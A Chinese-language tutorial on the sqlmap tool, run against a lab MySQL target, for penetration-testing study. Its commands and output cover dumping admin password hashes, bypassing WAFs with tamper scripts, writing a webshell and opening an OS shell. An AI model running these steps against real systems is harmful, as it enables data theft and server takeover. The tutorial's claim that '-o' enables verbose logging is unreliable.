---
title: "sqlmap：SQL 注入检测与利用"
date: 2025-08-04
categories: [知识仓库,工具使用]
tags: [sqlmap,SQL注入,布尔盲注,时间盲注,UNION,tamper,提权]
---

sqlmap 是 SQL 注入的自动化工具，从"判断有没有注入"到"把库拖出来"再到"拿 shell"，全流程都能做。它的价值不在于替代人工，而在于把注入点识别、数据库指纹、表结构枚举这些重复工作自动化，让人专注于判断和利用。

实验目标是 `http://192.168.1.10/login.php?id=1`，后台 MySQL。

### **<span style="color:#3498db">参数速查</span>**

下面按工具把本篇用到的参数列一遍，后面看到命令时可以直接回来对照。

**sqlmap**

| 参数 | 说明 |
| --- | --- |
| `-u` | 目标 URL，注入参数直接写在里面 |
| `-r` | 从文件读取原始 HTTP 请求，Burp 抓包保存后直接用 |
| `-p` | 指定只测哪个参数，多个参数时避免全测 |
| `--data` | POST 请求体，用于表单类注入点 |
| `--cookie` | 请求携带的 Cookie，也可以指定注入其中某个字段 |
| `--batch` | 所有交互用默认值，不中途询问 |
| `--level` | 探测深度 1-5，越高测试的参数和位置越多 |
| `--risk` | payload 破坏性 1-3，设为 3 会尝试写操作，可能改坏数据 |
| `--threads` | 并发线程数，时间盲注提速明显 |
| `--technique` | 限定注入方式：B 布尔、E 报错、U UNION、S 堆叠、T 时间、Q 内联 |
| `--tamper` | 加载 tamper 脚本改写 payload，用于绕 WAF |
| `--random-agent` | 每次请求随机 User-Agent |
| `--dbs` | 列出所有数据库 |
| `--current-user` | 查看当前数据库用户 |
| `--current-db` | 查看当前所在数据库 |
| `-D` / `-T` / `-C` | 指定数据库 / 表 / 列 |
| `--tables` | 列出指定库中的表 |
| `--columns` | 列出指定表中的字段 |
| `--dump` | 导出数据 |
| `--count` | 只统计行数，不导出，导大表前先看体积 |
| `--fresh-queries` | 忽略本地缓存，强制重新发请求 |
| `--is-dba` | 判断当前用户是否有 DBA 权限 |
| `--file-read` | 读取服务器上的文件 |
| `--file-write` | 把本地文件写入服务器，需配合 `--file-dest` |
| `--file-dest` | 指定写入的目标路径 |
| `--os-shell` | 尝试获取系统命令执行 |
| `-o` | 打开详细日志模式 |

### **<span style="color:#3498db">一、判断有没有注入</span>**

**最基础的探测**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch
```
{: .nolineno }

```text
[10:30:11] [INFO] testing connection to the target URL
[10:30:12] [INFO] checking if the target is protected by some kind of WAF/IPS
[10:30:15] [INFO] testing if the target URL content is stable
[10:30:16] [INFO] target URL content is stable
[10:30:18] [INFO] testing if GET parameter 'id' is dynamic
[10:30:19] [INFO] GET parameter 'id' appears to be dynamic
[10:30:25] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable
[10:30:41] [INFO] testing for SQL injection on GET parameter 'id'
[10:31:02] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND error-based' injectable
[10:31:05] [INFO] the back-end DBMS is MySQL
[10:31:05] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/192.168.1.10'
```
{: .nolineno }

从这几行能读出的信息：

- `target URL content is stable`：先确认同一个请求两次返回一致，否则后面所有对比都没有基准；
- `parameter 'id' is dynamic`：参数值变化会影响响应，说明这个参数确实进到业务逻辑里了；
- `might be injectable`：启发式初判，还不能下结论；
- `'MySQL >= 5.0 AND error-based' injectable`：这是确定了，而且方式是基于报错的；
- `back-end DBMS is MySQL`：顺手把数据库类型和版本范围也识别出来了。

`--batch` 表示所有需要交互提问的地方都自动选默认值，不做交互就跑完。不加这个参数的话，工具会在每一步停下来问你要不要继续。

**多条注入方式同时确认**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --level 3 --risk 2
```
{: .nolineno }

```text
sqlmap identified the following injection point(s) with a total of 87 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 5512=5512

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause
    Payload: id=1 AND (SELECT 6231 FROM(SELECT COUNT(*),CONCAT(0x717a...))

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: id=1 AND SLEEP(5)

    Type: UNION query
    Title: MySQL UNION query (NULL) - 2 columns
    Payload: id=-1 UNION ALL SELECT NULL,CONCAT(0x716b,...)
---
```
{: .nolineno }

同一个参数同时存在四种注入方式，这在老系统里很常见（过滤基本没做）。四条 `Payload` 就是最直接的证据，复制下来手动发一次，看响应是否符合预期，就能确认不是误报。

`--level` 控制测试的深度（1-5），值越高测试的参数和位置越多，包括 Cookie、User-Agent、Referer；`--risk` 控制 payload 的破坏性（1-3），3 会尝试 `UPDATE` 这类写操作，**可能改坏数据**，一般在实验环境才用。

CLI 输出里 `--` 分隔的这部分是一次性汇总的注入点，看清楚有几种、分别是什么作用：

- **boolean-based blind**：页面返回真/假两种状态，靠对比推断，慢但适用面广；
- **error-based**：数据库报错信息直接带出数据，最快，但要求报错回显；
- **time-based blind**：什么都不回显时靠响应时间差推断，最慢，通常要几十秒一条；
- **UNION query**：直接把数据拼到正常结果里，最快最直接，但要求列数和类型匹配。

### **<span style="color:#3498db">二、从注入点到数据</span>**

确认注入之后，第一步是拿数据库名和当前用户：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --dbs --current-user --current-db
```
{: .nolineno }

```text
current user: 'app@localhost'
current database: 'cms'

available databases [4]:
[*] cms
[*] information_schema
[*] mysql
[*] test
```
{: .nolineno }

`current user` 是 `app@localhost`，`current database` 是 `cms`。这一步信息量很大：如果当前用户是 `root`，后面能直接读文件；如果只有 `app` 权限，那就只能读这个库里的数据。

**列出表**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch -D cms --tables
```
{: .nolineno }

```text
Database: cms
[6 tables]
+--------------+
| admin        |
| article      |
| category     |
| comment      |
| config       |
| user_log     |
+--------------+
```
{: .nolineno }

`admin` 表是最有价值的目标，`config` 表通常存数据库连接信息。

**列出字段并导出**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch -D cms -T admin --columns
```
{: .nolineno }

```text
Database: cms
Table: admin
[5 columns]
+----------+-------------+
| Column   | Type        |
+----------+-------------+
| id       | int(11)     |
| username | varchar(50) |
| password | varchar(255)|
| email    | varchar(100)|
| role     | varchar(20) |
+----------+-------------+
```
{: .nolineno }

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch -D cms -T admin -C username,password,role --dump
```
{: .nolineno }

```text
Database: cms
Table: admin
[3 entries]
+----------+------------------------------------+-------+
| username | password                           | role  |
+----------+------------------------------------+-------+
| admin    | 21232f297a57a5a743894a0e4a801fc3   | super |
| editor   | e10adc3949ba59abbe56e057f20f883e   | admin |
| guest    | 5f4dcc3b5aa765d61d8327deb882cf99   | user  |
+----------+------------------------------------+-------+
```
{: .nolineno }

`21232f297a57a5a743894a0e4a801fc3` 是 32 位 MD5，`e10adc...` 和 `5f4dcc...` 也是。这种无盐 MD5 拿去 cmd5 或者 hashcat 跑字典基本秒出。

`-C` 指定要导出的列，不指定会导出整张表。表大的话可以先 `--count` 看行数再决定，避免导出几百万行把终端刷爆。

### **<span style="color:#3498db">三、常用参数分类</span>**

**指定注入位置**，不是每个参数都能自动识别，有时要手动告诉它：

```bash
# 只测指定参数
sqlmap -u "http://192.168.1.10/login.php?id=1&name=2" -p id

# POST 请求
sqlmap -u "http://192.168.1.10/login.php" --data="username=admin&password=123" -p username

# Cookie 注入
sqlmap -u "http://192.168.1.10/index.php" --cookie="PHPSESSID=abc; uid=1" -p uid

# 从 Burp 保存的请求文件读
sqlmap -r request.txt -p id
```
{: .nolineno }

`-r` 从文件读原始 HTTP 请求，这是实战里最常用的方式——Burp 抓到请求直接保存，sqlmap 读进来，请求头、Cookie、POST body 全都原样带上，不用手动拼参数。

**调整探测深度和并发**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch \
  --level=5 --risk=2 --threads=10 --technique=BEU
```
{: .nolineno }

`--technique` 指定只用哪几种方式：B=boolean、E=error、U=union、S=stacked、T=time、Q=inline。这里只用 B/E/U 三种快的，跳过慢的时间盲注。`--threads` 提到 10 并发，时间盲注的耗时会明显下降。

**绕过 WAF**，用 tamper 脚本改写 payload：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch \
  --tamper=space2comment,between,randomcase --random-agent
```
{: .nolineno }

常用的几个 tamper：

| 脚本 | 作用 |
| --- | --- |
| `space2comment` | 把空格换成 `/**/`，绕过空格过滤 |
| `randomcase` | 关键字大小写随机，绕过 `union`/`select` 关键词匹配 |
| `between` | 用 `BETWEEN` 替代 `>` 和 `=`，绕过符号过滤 |
| `charencode` | 对 payload 做 URL 编码 |
| `apostrophe` | 处理单引号被转义的情况 |

`--random-agent` 每次请求随机换 User-Agent，避免同一特征被规则命中。WAF 拦截时 sqlmap 会在输出里打印 `[WARNING] the web server responded with an error` 之类的提示，看到这个就该上 tamper 了。

**拿系统权限**：

```bash
# 判断当前用户是不是 DBA
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --is-dba
```
{: .nolineno }

```text
current user is DBA: True
```
{: .nolineno }

```text
[INFO] testing if user 'app' has DBA privileges
[INFO] user 'app' is DBA: True
```
{: .nolineno }

`is DBA: True` 说明这个数据库账号有最高权限，接下来的路就宽了：

```bash
# 读写文件（需要 secure_file_priv 允许）
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --file-read="/var/www/html/config.php"

# 写入 webshell
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch \
  --file-write=./shell.php --file-dest=/var/www/html/shell.php

# 命令执行（需要 DBA 且能写文件/开 UDF）
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --os-shell
```
{: .nolineno }

这三条按"读文件 → 写文件 → 命令执行"的顺序递进。`--os-shell` 只在 MySQL 的 `secure_file_priv` 为空或指向可写目录、且账号是 DBA 时才成功；不满足条件时会报 `unable to use file system`。实际拿到 DBA 权限后，最快的是 `--file-read` 读配置文件里的数据库密码，横向到别的系统。

### **<span style="color:#3498db">四、几个实用技巧</span>**

**用 `--dump-all` 前先看体积**：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch --count -D cms
```
{: .nolineno }

```text
Database: cms
+--------------+---------+
| Table        | Entries |
+--------------+---------+
| admin        | 3       |
| article      | 12480   |
| comment      | 88102   |
+--------------+---------+
```
{: .nolineno }

`article` 和 `comment` 加起来十万行，全量导出又慢又没必要。`--count` 先看数量，只导 `admin` 这类小表。

**会话缓存**，sqlmap 会把每次探测结果存在本地，重复跑同一个目标会直接复用：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch -D cms --dump --fresh-queries
```
{: .nolineno }

`--fresh-queries` 强制重新发请求。默认复用缓存的好处是快，但目标数据变了以后结果会是旧的，改完目标记得加这个参数。

**输出重定向到文件**，避免终端信息刷屏：

```bash
sqlmap -u "http://192.168.1.10/login.php?id=1" --batch -D cms -T admin --dump -o 2>&1 | tee sqlmap.log
```
{: .nolineno }

`-o` 打开详细模式，`tee` 同时输出到屏幕和文件，事后翻日志方便。

### **<span style="color:#3498db">五、判断结果的可靠性</span>**

sqlmap 的误报率不算低，尤其是时间盲注——网络抖动、服务器负载都会造成响应时间波动。判断一个注入点是否真实存在，除了看它的结论，还要自己复现一次：

```bash
# 把 sqlmap 给的 payload 手动发一次
curl "http://192.168.1.10/login.php?id=1%20AND%20SLEEP(5)"
```
{: .nolineno }

如果这个请求平均耗时确实到了 5 秒，说明时间盲注成立；正常请求或 `SLEEP(0)` 应该立刻返回。布尔盲注同理，`AND 1=1` 和 `AND 1=2` 的返回内容应该有明确差异。

报错注入最容易确认，payload 里带有 `extractvalue`、`updatexml` 这类函数，响应里会直接出现数据库报错信息，一眼就能看出来。

### **<span style="color:#3498db">注意</span>**

`--dump`、`--os-shell` 这类操作会**真实读取/写入数据**，在业务库上跑可能拖慢数据库、写坏表。评估阶段一般只做到 `--is-dba`，确认影响面即可；数据导出和拿 shell 这类破坏性操作，必须在明确授权的测试环境里做。另外 sqlmap 的请求特征很明显，有 WAF 的环境基本一跑就被拦，别指望它能悄悄完成。
